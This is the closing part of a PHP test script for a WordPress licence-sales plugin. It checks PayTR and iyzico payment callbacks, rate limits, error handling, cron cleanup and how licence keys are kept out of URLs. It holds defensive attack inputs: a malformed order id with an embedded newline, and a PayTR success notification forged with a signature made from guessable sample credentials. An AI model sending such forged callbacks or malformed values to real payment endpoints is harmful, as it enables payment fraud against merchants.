$outcome = $pOrders->settlePaytr($pPaytr->notification($notify('VKSILINMISSIPARIS00001', 'success', '499000')), $planOf);
$lines = $pIssuer->auditLines([Orders::UNMATCHED], $start);
check($outcome === 'unmatched' && count($lines) === $before + 1 && str_contains($lines[0]['detail'], 'VKSILINMISSIPARIS00001') && str_contains($lines[0]['detail'], '4.990,00'), 'PayTR bildirimi: sipariş bulunamadıysa "eşleşmedi" — sipariş no ve tutarla yönetici kaydına yazılır');
$low = $pOrders->create($plan, 'paytr', $form, null, '81.2.3.4');
check($pOrders->settlePaytr($pPaytr->notification($notify($low['id'], 'success', '100')), $planOf) === 'unmatched' && $status($low['id']) === 'mismatch', 'PayTR bildirimi: eksik tutar da yöneticiye bildirilir');
check($pOrders->settlePaytr($pPaytr->notification($notify('VKSILINMISSIPARIS00002', 'failed', '499000')), $planOf) === 'failed' && count($pIssuer->auditLines([Orders::UNMATCHED], $start)) === $before + 2, 'PayTR bildirimi: başarısız ödeme "eşleşmedi" sayılmaz');
$now = $start;

// ---------------- 1.5.1: WordPress katmanı (tests/wp-stubs.php; WordPress kurulu değil, saat gerçek saattir)
require __DIR__ . '/wp-stubs.php';
const WP_IYZICO_SECRET = 'test-iyzico-secret-key';
const WP_PAYTR = ['test-paytr-key', 'test-paytr-salt'];
$wpPdo = WpStubs::boot([
    'VERNUKO_IYZICO_API_KEY' => 'test-iyzico-api-key', 'VERNUKO_IYZICO_SECRET_KEY' => WP_IYZICO_SECRET, 'VERNUKO_IYZICO_SANDBOX' => true,
    'VERNUKO_PAYTR_MERCHANT_ID' => '123456', 'VERNUKO_PAYTR_MERCHANT_KEY' => WP_PAYTR[0], 'VERNUKO_PAYTR_MERCHANT_SALT' => WP_PAYTR[1],
    'VERNUKO_LICENSE_SALES_SECRET' => $secret,
]);
WpStubs::$options['vernuko_plans'] = ['yillik' => $plan->toArray(), 'yenileme' => $renewal->toArray()];
WpStubs::$options['vernuko_sales_settings'] = ['buy_url' => 'https://site.test/satin-al/', 'licenses_url' => 'https://site.test/lisanslarim/'];
$wpIssuer = Plugin::issuer();
$wpOrders = new Orders(new WpDb($GLOBALS['wpdb']), $wpIssuer);
$wpOrder = static fn (string $id): array => $wpPdo->query('SELECT * FROM wp_vernuko_orders WHERE id = ' . $wpPdo->quote($id))->fetch(PDO::FETCH_ASSOC) ?: [];
$toAdmin = static fn (): array => array_values(array_filter(WpStubs::$mails, static fn (array $m) => $m['to'] === 'yonetici@site.test'));
$toCustomer = static fn (): array => array_values(array_filter(WpStubs::$mails, static fn (array $m) => $m['to'] === 'isil@example.com'));
check(array_keys(Checkout::providers()) === ['iyzico', 'paytr'], 'WordPress: anahtarları yazılmış iki sağlayıcı da açık');

// POST v1/pay/iyzico is open to anyone: iyzico is asked only for an order of this site that waits for its payment,
// and not without limit from one address
$waiting = $wpOrders->create($plan, 'iyzico', $form, null, '81.2.3.4');
$wpOrders->setProviderToken($waiting['id'], 'tok');
WpStubs::$http = static fn () => [200, '{"status":"failure","errorCode":"5001","errorMessage":"sonuç yok"}'];
$url = Checkout::iyzicoReturnUrl('VKYOKBOYLEBIRSIPARIS01', 'tok');
check(WpStubs::$requests === [] && str_contains($url, 'vernuko_order=VKYOKBOYLEBIRSIPARIS01'), 'iyzico dönüşü: bilinmeyen sipariş için iyzico\'ya sorulmaz');
Checkout::iyzicoReturnUrl("VK\nX", 'tok');
check(WpStubs::$requests === [], 'iyzico dönüşü: sipariş numarası biçiminde olmayan değerle hiçbir şey yapılmaz');
for ($i = 0; $i < 70; $i++) {
    $url = Checkout::iyzicoReturnUrl($waiting['id'], 'tok');
}
// 70 calls: 30 a minute (60 if the minute changed while the loop ran)
check(count(WpStubs::$requests) >= 29 && count(WpStubs::$requests) <= 60, 'iyzico dönüşü: bir adresten dakikada en çok 30 kez iyzico\'ya sorulur (70 istekte ' . count(WpStubs::$requests) . ')');
check(str_contains($url, 'vernuko_order=' . $waiting['id']), 'iyzico dönüşü: sınırı aşan istek de sipariş sayfasına yönlendirilir');
$_SERVER['REMOTE_ADDR'] = '203.0.113.8';
WpStubs::$requests = [];
WpStubs::$mails = [];
WpStubs::$http = static fn () => $signed(['basketId' => $waiting['id'], 'price' => 4990.0, 'paidPrice' => 4990.0], WP_IYZICO_SECRET);
Checkout::iyzicoReturnUrl($waiting['id'], 'tok');
check($wpOrder($waiting['id'])['status'] === 'paid' && count($toCustomer()) === 1 && str_contains($toCustomer()[0]['body'], 'VRNK-'), 'iyzico dönüşü: başka adresteki müşterinin ödemesi kaydedilir, anahtar e-postayla gider');
Checkout::iyzicoReturnUrl($waiting['id'], 'tok');
check(count(WpStubs::$requests) === 1, 'iyzico dönüşü: ödenmiş sipariş için iyzico\'ya yeniden sorulmaz');

// PayTR: "paid" for an order this site does not have is acknowledged (or PayTR repeats it for ever) but not swallowed
WpStubs::$mails = [];
$ghost = $notify('VKSILINMISSIPARIS00009', 'success', '499000', ...WP_PAYTR);
check(Checkout::paytrReply($ghost) === 'OK', 'PayTR bildirimi: bulunamayan siparişe de "OK" (yoksa PayTR sonsuza dek yineler)');
$lines = $wpIssuer->auditLines([Orders::UNMATCHED], time() - 60);
check(count($lines) === 1 && count($toAdmin()) === 1 && str_contains($toAdmin()[0]['body'], 'VKSILINMISSIPARIS00009') && !str_contains($toAdmin()[0]['body'], 'isil@example.com'),
    'PayTR bildirimi: bulunamayan siparişin ödemesi yöneticiye e-postayla bildirilir ve kayda yazılır');
Checkout::paytrReply($ghost);
check(count($toAdmin()) === 1, 'PayTR bildirimi: aynı bildirim yinelenince yöneticiye ikinci e-posta gitmez');
WpStubs::$admin = true;
ob_start();
Checkout::ordersPage();
$page = (string) ob_get_clean();
check(substr_count($page, 'VKSILINMISSIPARIS00009') === 1 && str_contains($page, '4.990,00') && strpos($page, 'VKSILINMISSIPARIS00009') < strpos($page, '<table'), 'Siparişler sayfası: lisansı verilemeyen ödeme en üstte, sipariş numarası ve tutarıyla, bir kez görünür');
$known = $wpOrders->create($plan, 'paytr', $form, null, '81.2.3.4');
WpStubs::$mails = [];
check(Checkout::paytrReply($notify($known['id'], 'success', '499000', ...WP_PAYTR)) === 'OK' && $wpOrder($known['id'])['status'] === 'paid' && count($toCustomer()) === 1 && $toAdmin() === [],
    'PayTR bildirimi: bilinen sipariş ödenir, anahtar müşteriye gider');
check(Checkout::paytrReply(['hash' => 'x'] + $notify($known['id'], 'success', '499000', ...WP_PAYTR)) !== 'OK', 'PayTR bildirimi: sahte hash "OK" almaz');
// The database fails while the notification is handled: no "OK" (PayTR tries again later), nothing internal in the reply
$retried = $wpOrders->create($plan, 'paytr', $form, null, '81.2.3.4');
$log = tempnam(sys_get_temp_dir(), 'vk-log');
ini_set('error_log', $log);
$GLOBALS['wpdb']->down = true;
try {
    $reply = Checkout::paytrReply($notify($retried['id'], 'success', '499000', ...WP_PAYTR));
} catch (Throwable $t) {
    $reply = 'taştı: ' . get_class($t);
}
$GLOBALS['wpdb']->down = false;
check(!str_starts_with($reply, 'OK') && !str_contains($reply, 'taştı') && !str_contains($reply, 'gone away') && !str_contains($reply, 'vernuko_'), 'PayTR bildirimi: veritabanı hatasında "OK" denmez, hata dışarı taşmaz, iç ayrıntı yazılmaz (' . $reply . ')');
check(Checkout::paytrReply($notify($retried['id'], 'success', '499000', ...WP_PAYTR)) === 'OK' && $wpOrder($retried['id'])['status'] === 'paid', 'PayTR bildirimi: veritabanı dönünce yinelenen bildirim kaydedilir');

// The licensing endpoints: a database failure is the plugin's own 500 reply, not a PHP fatal
Plugin::registerRoutes();
Checkout::routes();
$GLOBALS['wpdb']->down = true;
try {
    $r = WpStubs::rest('vernuko/v1/activate', new WP_REST_Request(json: ['licenseKey' => 'VRNK-AAAAA-AAAAA-AAAAA-AAAAA', 'deviceHash' => str_repeat('a', 32)]));
    check($r->status === 500 && array_keys($r->data) === ['code', 'message'] && $r->data['code'] === 'server.error' && !str_contains($r->data['message'], 'gone away'), 'WordPress: v1/activate veritabanı hatasında 500 server.error, iç ayrıntı sızmaz');
    $body = json_encode(['saleId' => 'shop-4001', 'customerName' => 'X']);
    $r = WpStubs::rest('vernuko/v1/sales', new WP_REST_Request(headers: ['x_vernuko_signature' => ExternalSales::sign($secret, $body, time())], body: $body));
    check($r->status === 500 && $r->data['code'] === 'server.error', 'WordPress: v1/sales veritabanı hatasında 500 server.error');
    $url = Checkout::iyzicoReturnUrl($retried['id'], 'tok');
    check(str_contains($url, 'vernuko_order=' . $retried['id']), 'WordPress: iyzico dönüşü veritabanı hatasında da müşteriyi sipariş sayfasına yollar');
} catch (Throwable $t) {
    check(false, 'WordPress: veritabanı hatası uç noktadan dışarı taştı: ' . get_class($t));
}
$GLOBALS['wpdb']->down = false;
$logged = (string) file_get_contents($log);
check($logged !== '' && !str_contains($logged, 'gone away') && !str_contains($logged, 'isil@example.com') && !str_contains($logged, 'VRNK-'), 'WordPress: sunucu günlüğüne yalnızca nerede olduğu yazılır (SQL, e-posta, anahtar yok)');
ini_restore('error_log');
unlink($log);

// The daily job (WP-Cron): a payment that was started but never reported back is asked from iyzico
Checkout::boot();
do_action('init');
check((WpStubs::$scheduled[Checkout::CRON_HOOK] ?? null) === 'daily' && isset(WpStubs::$actions[Checkout::CRON_HOOK]), 'WordPress: günlük iş zamanlanır');
$lost = $wpOrders->create($plan, 'iyzico', $form, null, '81.2.3.4');
$wpOrders->setProviderToken($lost['id'], 'tok');
$fresh = $wpOrders->create($plan, 'iyzico', $form, null, '81.2.3.4');
$wpOrders->setProviderToken($fresh['id'], 'tok');
$abandoned = $wpOrders->create($plan, 'paytr', $form, null, '81.2.3.4'); // the form was sent, the provider never reached
$wpPdo->exec('UPDATE wp_vernuko_orders SET created_at = ' . (time() - 2 * 3600) . ' WHERE id = ' . $wpPdo->quote($lost['id']));
$wpPdo->exec('UPDATE wp_vernuko_orders SET created_at = ' . (time() - 4 * 86400) . ' WHERE id = ' . $wpPdo->quote($abandoned['id']));
$givenUp = $wpOrders->create($plan, 'paytr', $form, null, '81.2.3.4'); // the card form was shown; PayTR never reported
$wpOrders->setProviderToken($givenUp['id'], 'tok-paytr');
$wpPdo->exec('UPDATE wp_vernuko_orders SET created_at = ' . (time() - 31 * 86400) . ' WHERE id = ' . $wpPdo->quote($givenUp['id']));
WpStubs::$requests = [];
WpStubs::$mails = [];
WpStubs::$http = static fn () => $signed(['basketId' => $lost['id'], 'price' => 4990.0, 'paidPrice' => 4990.0], WP_IYZICO_SECRET);
do_action(Checkout::CRON_HOOK);
check($wpOrder($lost['id'])['status'] === 'paid' && count($toCustomer()) === 1 && count(WpStubs::$requests) === 1, 'günlük iş: müşterinin dönmediği ödenmiş iyzico siparişi bulunur, lisans e-postayla gider (yeni sipariş henüz sorulmaz)');
check($wpOrder($abandoned['id']) === [] && $wpOrder($fresh['id'])['status'] === 'pending', 'günlük iş: ödemesi hiç başlatılmamış eski sipariş silinir, yenisi kalır');
ob_start();
Checkout::ordersPage();
$page = (string) ob_get_clean();
check($wpOrder($givenUp['id']) === [] && str_contains($page, $givenUp['id']) && !str_contains($page, $abandoned['id']), 'günlük iş: 30 günde sonucu gelmeyen başlatılmış sipariş silinir ve Siparişler sayfasında numarasıyla anılır');
Plugin::deactivate();
check(!isset(WpStubs::$scheduled[Checkout::CRON_HOOK]), 'WordPress: eklenti devre dışı kalınca günlük iş kaldırılır');

// A PayTR payment that was started (the card form was shown) is marked as started, so it is kept like iyzico's
$_SERVER['REQUEST_METHOD'] = 'POST';
$_POST = ['vernuko_plan' => 'yillik', '_vknonce' => wp_create_nonce('vernuko_checkout_yillik'), 'vk_terms' => '1', 'vk_privacy' => '1', 'vk_provider' => 'paytr'];
foreach ($form as $k => $value) {
    $_POST['vk_' . $k] = $value;
}
WpStubs::$http = static fn () => [200, '{"status":"success","token":"tok-paytr-iframe"}'];
Checkout::handlePost();
$_POST = [];
$_SERVER['REQUEST_METHOD'] = 'GET';
$shown = $wpPdo->query("SELECT provider_token FROM wp_vernuko_orders WHERE provider = 'paytr' ORDER BY rowid DESC LIMIT 1")->fetchColumn();
check(($GLOBALS['vernuko_checkout_state']['paytr_token'] ?? null) === 'tok-paytr-iframe' && $shown === 'tok-paytr-iframe', 'PayTR: kart formu gösterilen sipariş "ödemesi başlatıldı" diye işaretlenir (3 günde silinmez)');

// "Yenile" on the licenses page: the key is never part of an address
$mine = $wpIssuer->createLicense('Işıl Güzel', 'isil@example.com', null, 'Standart', 1, 365, 'manual', null, [], null, Products::RANDEVU);
$_COOKIE['vk_session'] = MagicLink::create($wpIssuer->keySecret(), 'isil@example.com', time());
$page = Checkout::licensesShortcode();
preg_match_all('/(?:href|action|src)="([^"]*)"/', $page, $addresses);
check(str_contains($page, '<code>' . $mine['key'] . '</code>') && str_contains($page, 'Yenile') && !str_contains(implode(' ', $addresses[1]), 'VRNK-') && !str_contains($page, 'anahtar='),
    'Lisanslarım: "Yenile" anahtarı adrese yazmaz');
check(str_contains($page, 'name="vk_renew_key" value="' . $mine['key'] . '"') && str_contains($page, 'method="post" action="https://site.test/satin-al/?paket=yenileme"'), 'Lisanslarım: "Yenile" anahtarı form alanıyla (POST) yollar');
$_POST = ['vk_renew_key' => $mine['key']];
check(str_contains(Checkout::checkoutShortcode(['plan' => 'yenileme']), 'name="vk_license_key" value="' . $mine['key'] . '"'), 'Satın alma sayfası: "Yenile" ile gelen anahtar yenileme formuna yazılır');
$_POST = [];
unset($_COOKIE['vk_session']);

// A site whose wp-config still has a sample's filler values (constants are per process: a separate one)
$sample = <<<'PHP'
    <?php
    require $argv[1];
    use Vernuko\License\{Checkout, Orders, Plugin, WpDb};
    WpStubs::boot(['VERNUKO_PAYTR_MERCHANT_ID' => '123456', 'VERNUKO_PAYTR_MERCHANT_KEY' => '...', 'VERNUKO_PAYTR_MERCHANT_SALT' => '...',
        'VERNUKO_IYZICO_API_KEY' => 'your-api-key', 'VERNUKO_IYZICO_SECRET_KEY' => 'your-secret-key']);
    update_option('vernuko_plans', ['yillik' => ['name' => 'Yıllık', 'price_kurus' => 499000, 'devices' => 1, 'days' => 365]]);
    $orders = new Orders(new WpDb($GLOBALS['wpdb']), Plugin::issuer());
    $o = $orders->create(Checkout::plans()['yillik'], 'paytr', ['name' => 'Ali Veli', 'email' => 'ali@example.com', 'phone' => '0532 123 45 67', 'address' => 'Cd. 1', 'city' => 'İzmir'], null, '81.2.3.4');
    // Signed with the filler anyone can guess
    $forged = ['merchant_oid' => $o['id'], 'status' => 'success', 'total_amount' => '499000', 'hash' => base64_encode(hash_hmac('sha256', $o['id'] . '...' . 'success' . '499000', '...', true))];
    echo json_encode(['providers' => array_keys(Checkout::providers()), 'ok' => Checkout::paytrReply($forged) === 'OK', 'status' => $orders->find($o['id'])['status']]);
    PHP;
$script = tempnam(sys_get_temp_dir(), 'vk-wp');
file_put_contents($script, $sample);
$out = json_decode((string) shell_exec(escapeshellarg(PHP_BINARY) . ' ' . escapeshellarg($script) . ' ' . escapeshellarg(__DIR__ . '/wp-stubs.php')), true);
unlink($script);
check($out === ['providers' => [], 'ok' => false, 'status' => 'pending'], 'WordPress: wp-config\'de örnek değer ("...", "your-api-key") kalmış sağlayıcı kapalıdır; o değerle imzalanmış sahte PayTR bildirimi sipariş ödetmez (' . json_encode($out) . ')');

echo $failures === 0 ? "OK ($count kontrol)\n" : "$failures/$count BAŞARISIZ\n";
exit($failures === 0 ? 0 : 1);
